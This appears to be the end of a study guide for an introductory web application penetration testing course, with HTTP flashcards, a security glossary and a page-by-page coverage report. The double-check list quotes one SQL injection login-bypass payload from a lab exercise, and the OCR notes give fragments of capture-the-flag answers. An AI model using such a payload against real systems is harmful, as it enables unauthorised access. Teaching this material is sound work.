30. What are the four parts of an HTTP message? -> Start line, headers, blank
    line, optional body.
31. What does `\r\n` mean? -> Carriage return plus line feed, the same as
    pressing enter.
32. What are the three fields of a request line? -> Method, target, HTTP
    version.
33. What are the three fields of a status line? -> Version, status code,
    reason phrase.
34. Which request header is required in HTTP/1.1? -> `Host`.
35. What does the `Host` header enable? -> Many websites on one IP address.
36. What does `Accept` mean? -> The media types the client can handle.
37. What does `Accept-Encoding` mean? -> The content encodings the client can
    decompress.
38. What does `Connection: keep-alive` do? -> Reuses the TCP connection for
    further requests.
39. What does `Set-Cookie` do? -> Asks the client to store a cookie and send
    it on later requests.
40. Which method is safe and idempotent? -> `GET`, and also `HEAD` and
    `OPTIONS`.
41. Which method is idempotent but not safe? -> `PUT`, and also `DELETE`.
42. Which method returns headers only? -> `HEAD`.
43. Which method lists what a resource allows? -> `OPTIONS`, read through the
    `Allow` header.
44. What does `curl -I` send? -> A `HEAD` request.
45. What does `curl --upload-file` send? -> A `PUT` request with the file as
    the body.
46. What does `DAV: 1,2` mean? -> WebDAV versions 1 and 2 are supported.
47. What is a web shell? -> A script on the server that runs the commands you
    pass to it.
48. What user does a PHP web shell usually run as? -> The web server user,
    such as `www-data`.
49. What is HTTPS? -> HTTP carried inside TLS, with encryption and server
    authentication.
50. What does HTTPS not protect? -> The application itself. Injection works
    the same over TLS.
51. What is spidering? -> Automatic discovery of URLs by following links,
    loud and active.
52. What is crawling? -> Navigating the application as a user would, quiet
    and mostly passive.
53. What is directory bruteforcing? -> Requesting thousands of guessed names
    and reporting the ones that exist.
54. Which Gobuster mode finds virtual hosts? -> `vhost`.
55. What does `-b` do in Gobuster? -> Hides the listed status codes.
56. What is a CMS? -> A platform for creating, managing and publishing web
    content.
57. Where do most CMS vulnerabilities live? -> In plugins and themes, not the
    core.
58. What is the first step of the CMS methodology? -> Information gathering
    and enumeration: version, users, plugins, themes.

## 8. Glossary

**A**

**Accept** - A request header listing the media types the client can handle,
such as HTML or JSON.

**Accept-Encoding** - A request header listing the content encodings the
client can decompress, such as gzip and deflate.

**Access control** - The check that decides whether an authenticated user may
perform an action. Broken access control is a missing or weak check.

**Allow** - A response header listing the methods a resource accepts.

**API** - Application Programming Interface. A defined way for two systems to
exchange data.

**Application server** - The component that runs the application's code and
talks to the database.

**Authentication** - Proving who a user is.

**Authorization** - Deciding what an authenticated user may do.

**C**

**Cache-Control** - A response header that tells caches whether and how long
they may store the response.

**CDN** - Content Delivery Network. A set of servers that distribute static
content worldwide.

**Client-side** - Code that runs in the user's browser: HTML, CSS, JavaScript
and storage.

**CMS** - Content Management System. A platform for creating and publishing
web content, such as WordPress.

**Content-Length** - A header giving the size of the body in bytes.

**Content-Type** - A header giving the media type of the body.

**Cookie** - A small value the server asks the client to store and send back
on later requests.

**Crawling** - Navigating an application as a user would, following links and
submitting forms, to map it quietly.

**CSRF** - Cross-Site Request Forgery. Making a logged-in user perform an
action without knowing.

**D**

**DAV** - The WebDAV compliance header. `DAV: 1,2` means versions 1 and 2 are
supported.

**DELETE** - The HTTP method that removes a resource.

**Directory bruteforcing** - Requesting thousands of guessed paths and
reporting the ones that exist.

**DoS** - Denial of Service. Overwhelming a service so real users cannot use
it. DDoS is the distributed form.

**E**

**Encoding** - Converting data into a representation a system can transmit or
store, such as URL encoding or gzip.

**F**

**File upload vulnerability** - A flaw that lets an attacker place a file the
server will later execute or serve.

**G**

**GET** - The HTTP method that reads a resource without changing state.

**Gobuster** - A Go-based enumeration tool with `dir`, `vhost` and `dns`
modes.

**H**

**HEAD** - The HTTP method that returns headers only.

**Header** - A `Name: Value` line in a request or response that carries
metadata.

**Host** - The request header that names the site the client wants, which is
how one IP serves many sites.

**HTTP** - Hypertext Transfer Protocol. A stateless, text-based application
layer protocol over TCP.

**HTTPS** - HTTP carried inside TLS, with encryption and server
authentication.

**Hydra** - A password testing tool that supports form-based login attacks.

**I**

**Idempotent** - A request that produces the same result whether sent once or
many times.

**Injection** - Sending input that a parser treats as code, such as SQL
injection or command injection.

**J**

**JSON** - JavaScript Object Notation. A lightweight text format for
exchanging data.

**L**

**Least privilege** - Giving a user or process only the rights it needs.

**M**

**Method** - The verb of an HTTP request: `GET`, `POST`, `PUT`, `PATCH`,
`DELETE`, `HEAD` or `OPTIONS`.

**Misconfiguration** - A security weakness caused by settings rather than
code, such as a directory listing or an open `PUT` method.

**N**

**Nikto** - A web server scanner that checks for known files,
misconfigurations and vulnerable components.

**O**

**OPTIONS** - The HTTP method that reports what a resource allows.

**P**

**Parameter** - A named input in a URL or a body, such as `?file=flag.txt`.

**Path traversal** - Using `../` to read a file outside the intended
directory.

**PATCH** - The HTTP method that applies partial changes to a resource.

**POST** - The HTTP method that submits data for processing and may change
state.

**PUT** - The HTTP method that creates or replaces a resource at a URL.

**R**

**REST** - Representational State Transfer. An architectural style that uses
standard HTTP methods for data interchange.

**Risk** - The likelihood of a threat exploiting a vulnerability, multiplied
by the impact.

**S**

**Safe method** - A method that does not change server state: `GET`, `HEAD`,
`OPTIONS`.

**Session** - A server-side record of a user's state, identified by a cookie
or token.

**SOAP** - Simple Object Access Protocol. A protocol for structured
information exchange using XML.

**Spidering** - Automatic discovery of URLs by following links recursively.
Loud and active.

**SQL injection** - Sending input that changes the structure of a database
query.

**SSRF** - Server-Side Request Forgery. Making the server send a request on
the attacker's behalf.

**Stateless** - A protocol that keeps no memory between requests.

**T**

**Threat** - A potential source of harm.

**TLS** - Transport Layer Security. The cryptographic protocol that carries
HTTPS.

**U**

**User-Agent** - The request header that identifies the client software.

**V**

**Vulnerability** - A weakness a threat can exploit.

**W**

**WAF** - Web Application Firewall. A filter that inspects HTTP traffic and
blocks known attack patterns.

**Web shell** - A script on a server that runs commands passed to it.

**WebDAV** - A set of HTTP extensions for authoring content, including `PUT`,
`DELETE`, `PROPFIND` and `MOVE`.

**WordPress** - The most widely used open-source CMS, extended through plugins
and themes.

**WPScan** - A WordPress scanner that enumerates the version, users, plugins
and themes, and matches them to known issues.

**X**

**XML** - eXtensible Markup Language. A tagged format for structured data.

**XSS** - Cross-Site Scripting. Injecting script into a page other users view.

## 9. Coverage Report

### 9.1 Page map

| Page | Content | Block |
|---|---|---|
| 1 | Course topics, what web applications are | 3.1 |
| 2 | How web applications work, five properties | 3.2 |
| 3 | Web application security, importance | 3.3 |
| 4 | Importance continued, security practices | 3.3, 3.4 |
| 5 | Practices continued, security testing | 3.4 |
| 6 | Testing types, penetration testing | 3.5 |
| 7 | Testing vs pentesting, comparison table | 3.5 |
| 8 | Threats intro, threat definition | 3.6 |
| 9 | Risk definition, threat table part 1 | 3.6, 3.7 |
| 10 | Threat table part 2, architecture | 3.7, 3.8 |
| 11 | Components table, client-side processing | 3.8, 3.9 |
| 12 | Client-side tech, server-side tech | 3.9, 3.10 |
| 13 | Server-side cont, data flow, interchange | 3.10, 3.11 |
| 14 | APIs, JSON, XML | 3.11 |
| 15 | REST, SOAP, security technologies | 3.11, 3.12 |
| 16 | External technologies, architecture diagram | 3.12, 3.13 |
| 17 | Render flow, browser parsers | 3.14 |
| 18 | HTTP protocol, message shape | 3.15, 3.16 |
| 19 | Request line, headers, body | 3.17, 3.18 |
| 20 | Request example, method table | 3.19, 3.20 |
| 21 | Host header, Accept-Encoding | 3.18, 3.20 |
| 22 | Connection header, response components | 3.18, 3.21 |
| 23 | Response example, Cache-Control | 3.21, 3.22 |
| 24 | Cache directives, Server header | 3.22, 3.21 |
| 25 | curl -v GET, curl -I | 3.23 |
| 26 | curl OPTIONS | 3.19, 3.23 |
| 27 | curl with a custom user agent | 3.23 |
| 28 | curl POST against a login | 3.23 |
| 29 | PUT upload, DELETE request | 3.24 |
| 30 | OPTIONS on uploads, upload, listing | 3.24, 3.25 |
| 31 | Backdoor execution, os-release output | 3.25 |
| 32 | HTTPS, SSL and TLS | 3.26 |
| 33 | Spidering, crawling, CTF 1 brief | 3.27, 3.28 |
| 34 | Gobuster run, File Viewer page | 3.28 |
| 35 | Flag 2, flag 1, login page, Hydra | 3.28, 3.29 |
| 36 | Profile page, flag 3 | 3.29 |
| 37 | SQL injection, flag 4, Nikto | 3.30, 3.5 |
| 38 | File and directory bruteforcing | 3.31 |
| 39 | Gobuster modes, two runs | 3.32 |
| 40 | CMS definition, why target CMSs | 3.33 |
| 41 | CMS concerns, methodology part 1 | 3.33 |
| 42 | Methodology part 2, WordPress intro | 3.33, 3.34 |
| 43 | WordPress vulnerabilities, methodology | 3.34 |
| 44 | Methodology part 2, nmap, WPScan | 3.34 |

### 9.2 Unclear items

Fourteen items were unreadable or ambiguous in the source. Each one is marked
here with the best reading and the reason.

1. p20: the request example sits inside a screenshot and the `User-Agent` line
   wraps. The continuation is read as `Gecko/20100101 Firefox/36.0`.
2. p25: OCR read `PHP/5.5.9-lubuntu4.25`. The render shows
   `PHP/5.5.9-1ubuntu4.25`, with a digit one.
3. p27: OCR read `Refresh: Q;url=`. The render shows `Refresh: 0;url=`, with a
   zero. Uncertain only because the glyph is small.
4. p29: the `PUT` response body is cut off after `<title>`. The status code is
   not visible, so the guide describes the response shape instead of claiming
   a code.
5. p30: the `Allow` header wraps across two lines in the capture. It is joined
   here as one list, and the exact spacing is uncertain.
6. p31: the request line ends with a trailing `|` and nothing after it.
   Reproduced as displayed.
7. p34: the File Viewer page lists nine attack types and the last two are cut
   at the right edge. Only the legible seven are named.
8. p35: OCR read `FLAG2_05b4fa9d2ble49e2...`. The render shows `2b1e49e2`,
   with a digit one.
9. p35: OCR read `FLAG1_...98429d6el1fa6a230`. The render shows `6e1fa6a230`.
10. p36: OCR read `FLAG3_...a0678a6cC955301`. The render shows `6c955301`.
11. p37: OCR dropped the underscore in `FLAG4_f370893e...`. The render shows
    it, and the flag is reproduced with the underscore.
12. p37: the SQL injection payload is shown in a browser save-password prompt.
    The quoting is legible, but the exact trailing characters after `--` are
    uncertain.
13. p38: the bullet list ends with stray `\` and `it` marks from the slide
    graphic. Removed as artefacts.
14. p44: the second WPScan line ends with `s3-spidering-wordlist.txt`. The
    argument is unclear and is flagged for verification.

### 9.3 Double-check items

Ten items are worth a second look before you rely on them.

1. p44: `s3-spidering-wordlist.txt` may be a second wordlist, a typo, or a
   fragment of a longer path. Verify before reproducing the command.
2. p37: the SQL injection payload's exact quoting. `admin' OR "1=1"; --` is
   the reading, and the double quotes around `1=1` are MySQL-specific.
3. p29: the `PUT` response status is not visible. Confirm it is `201` on your
   own lab before quoting a code.
4. p30: the order of the `Allow` header values. The set is certain, the order
   is not.
5. p35: the `2b1e49e2` segment of flag 2. It is the one segment that OCR read
   as `2ble49e2`, and the digit one is confirmed only from the render.
6. p27: `Refresh: 0;url=` uses a zero. A letter O would be a different header
   value and a different behaviour.
7. p24: `max-age=<SECONDS>` uses angle brackets as syntax, not as literal
   characters. The directive is `max-age=3600`, not `max-age=<3600>`.
8. p10: "Inadequate Access Controls" and "Broken Access Control" share one
   description on the slide. They are treated as one idea here.
9. p34: the File Viewer page lists nine attack types and two are cut off. The
   guide names only the seven that are legible.
10. p20: the method table says `HEAD` is used to check "resource existence or
    modification dates". Reproduced as displayed, though `HEAD` returns no
    body and therefore no modification date in the body.

### 9.4 Coverage confirmation

Every page from 1 to 44 appears in exactly one place in the page map, and
every one of the seven course topics maps to at least one block.

| Course topic | Blocks |
|---|---|
| Introduction to web application security testing | 3.1 to 3.5 |
| Common web application threats | 3.6, 3.7 |
| Web application architecture | 3.8, 3.13 |
| Web application technologies | 3.9 to 3.12 |
| HTTP protocol fundamentals | 3.14 to 3.16 |
| HTTP requests and responses | 3.17 to 3.25 |
| HTTPS | 3.26 |

The practical material on pages 33 to 44 is covered by blocks 3.27 to 3.34,
and the four CTF 1 flags appear in blocks 3.28 to 3.30 with their exact
values. The two Gobuster runs, the WebDAV upload chain and the WPScan
enumeration are reproduced with the commands and the output the slides show.

Nothing in the deck was skipped. Where the deck showed a picture instead of
text, the picture is described as a text diagram and labelled as such. Where
the deck showed a capture that was cut off, the guide says so and describes
the shape of the missing output instead of inventing it.
